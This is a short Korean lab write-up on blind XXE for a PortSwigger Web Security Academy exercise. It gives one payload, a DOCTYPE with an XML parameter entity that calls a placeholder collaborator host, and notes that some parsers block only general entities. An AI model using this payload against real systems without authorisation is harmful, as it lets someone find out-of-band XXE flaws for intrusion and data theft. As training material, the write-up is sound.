# XML 파라미터 엔티티와 OOB 상호작용을 이용한 Blind XXE

- 원문: [Lab](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

XML 파라미터 엔티티를 이용한 blind OOB.

## 풀이

일반 엔티티가 막히면 파라미터 엔티티로 외부 요청을 유발.

```
<!DOCTYPE x [ <!ENTITY % xxe SYSTEM "http://COLLABORATOR/"> %xxe; ]>
```

## 포인트

- 일부 파서는 일반 엔티티만 막고 파라미터 엔티티는 허용.
